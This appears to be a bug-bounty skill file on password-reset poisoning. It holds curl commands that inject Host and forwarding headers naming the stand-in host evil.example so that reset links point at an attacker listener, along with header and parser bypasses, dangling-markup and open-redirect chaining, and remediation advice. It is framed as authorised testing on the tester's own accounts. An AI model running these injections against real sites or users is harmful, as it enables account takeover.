---
name: password-reset-poisoning
description: "Use when the password-reset flow emails a link whose host, path, or query depends on a request-controlled header or value. Covers Host header and X-Forwarded-Host injection into reset links, dangling markup around the reset URL, reset token leakage via referrer or logs, and reset-token predictability or non-invalidation. Routes to web-cache-poisoning when the reset page is cached and to saml-sso-attacks when reset is federated. Also use for 'reset link host', 'forgot password takeover', or 'reset token leak'."
sources: community, public_research
---

# Password Reset Poisoning

Password reset poisoning manipulates the host or rendering of the reset email so the victim's token is delivered to an attacker-controlled destination, or leaks it through markup. It abuses the server's trust in the `Host` header (and forwarding headers) when generating absolute URLs in outbound email. Programs pay because a single victim triggering a reset hands over a token that logs the attacker into the account: direct account takeover, often the highest-severity bug class.

## When to use
- A `/forgot-password`, `/reset`, or `/account/recovery` endpoint emails a link.
- The application builds the reset URL from the incoming `Host` header, `X-Forwarded-Host`, `X-Forwarded-Server`, or a `url`/`redirect` parameter.
- The reset email renders the token or link into HTML (potential dangling markup / injection).
- Reset tokens that are not single-use, never expire, or are predictable.
- Federated/SSO reset flows where the email is sent by a third party on the target's behalf.

## Detection
Trigger a reset for a test account and inspect the email's link and headers.

```bash
# Baseline: does the reset link host follow the request Host?
curl -s -i "https://target.example/forgot-password" \
  -H "Host: target.example" -H "Content-Type: application/json" \
  -d '{"email":"attacker-test@example.com"}'
# Compare with an injected host:
curl -s -i "https://target.example/forgot-password" \
  -H "Host: evil.example" -H "Content-Type: application/json" \
  -d '{"email":"attacker-test@example.com"}'

# Forwarding-header variants:
for H in "X-Forwarded-Host: evil.example" "X-Forwarded-Server: evil.example" \
         "X-Host: evil.example" "X-Original-URL: https://evil.example"; do
  echo "== $H =="
  curl -s -o /dev/null -w "%{http_code}\n" "https://target.example/forgot-password" \
    -H "$H" -d 'email=attacker-test@example.com'
done
```

| Signal | Interpretation |
| --- | --- |
| Email link host matches your injected host | Host-header poisoning; token will be sent to you |
| Link host unchanged but path/query injectable | Partial poisoning; test dangling markup |
| Link host uses a hardcoded/allowlisted base | Not poisoning via host; check other vectors |
| `Host: target.example:@evil.example` reflected as authority | URL parser confusion; token leak likely |

## Confirmation
Prove the victim's token arrives at a destination you control, using an account you own end to end.

1. Use a test mailbox you control for the victim account.
2. Trigger the reset with the injected host / forwarding header so the link points at your listener.
3. Confirm the email contains a link whose authority is your controlled host, with a valid token.
4. Fetch your listener's access log to show the token was captured (you may only do this for your own test account).
5. For dangling markup, host a page that captures the leaked markup/token and show it in the log.
6. Show the token is accepted by the real reset endpoint (use it on your own account, then rotate the password back).
7. Never capture or use a real user's token; use only accounts you own.

**False-positive discipline:**
- Marker uniqueness: use a random subdomain (`rstmark987abc.evil.example`) and confirm it appears verbatim in the email link.
- Verify the injected host actually changed the email, not just the response to the client.
- Confirm the token in the link is valid and single-use behavior is documented.
- Test token reuse: request twice and check whether the first token is invalidated.
- Distinguish email-only leakage (already severe) from full ATO; report the highest proven step.

## Bypass Techniques
- If `Host` is validated, try `X-Forwarded-Host`, `X-Forwarded-Server`, `X-Forwarded-For` (some frameworks use it), `X-Host`, and `X-Forwarded-Prefix`.
- Duplicate `Host` headers or `Host: target.example:80@evil.example` to exploit parser disagreement between the proxy and app.
- Trailing dot / case: `Host: target.example.` or mixed case may bypass a naive allowlist.
- `X-Original-URL` / `X-Rewrite-URL` may influence the generated absolute URL.
- Dangling markup: inject `">` style breaks into the email HTML so the token spills to your host.
- If the link uses a `redirect`/`next` parameter, combine with an open redirect to bounce the token to you.

## Impact & Escalation
- Direct account takeover: the attacker receives the victim's reset token and sets a new password.
- Leaked tokens via logs, referrer headers, or third-party email scanners enable later ATO.
- Non-invalidated or non-expiring tokens permit repeated or delayed takeover.
- Escalate to admin/privileged accounts for wider blast radius.
- Quantify: any user of the reset flow is a target; ATO for high-value roles is the ceiling.

## Reporting Notes
- Provide the exact reset request with the injected header and the resulting email link (redact real addresses; use your test account).
- Include the listener access log proving the token arrived, and the successful use on your own account.
- Demonstrate whether the token is single-use and invalidates prior tokens.
- CVSS guidance: account takeover via a single victim-triggered request is High/Critical.
- Remediation: never derive email link hosts from request headers; use a configured, allowlisted base URL; render tokens as text not raw markup; make tokens single-use and short-lived; bind to the account.
- Note all testing used accounts you own and the password was rotated back.

## References
- [PortSwigger Web Security Academy — Password reset poisoning](https://portswigger.net/web-security/host-header/exploiting/password-reset-poisoning)
- [PortSwigger Web Security Academy — Host header attacks](https://portswigger.net/web-security/host-header)
- [OWASP WSTG — Testing for Account Enumeration and Guessable User Account](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/03-Identity_Management_Testing/04-Testing_for_Account_Enumeration_and_Guessable_User_Account)
- [HackerOne Hacktivity — password reset reports](https://hackerone.com/hacktivity?querystring=password%20reset%20poisoning)
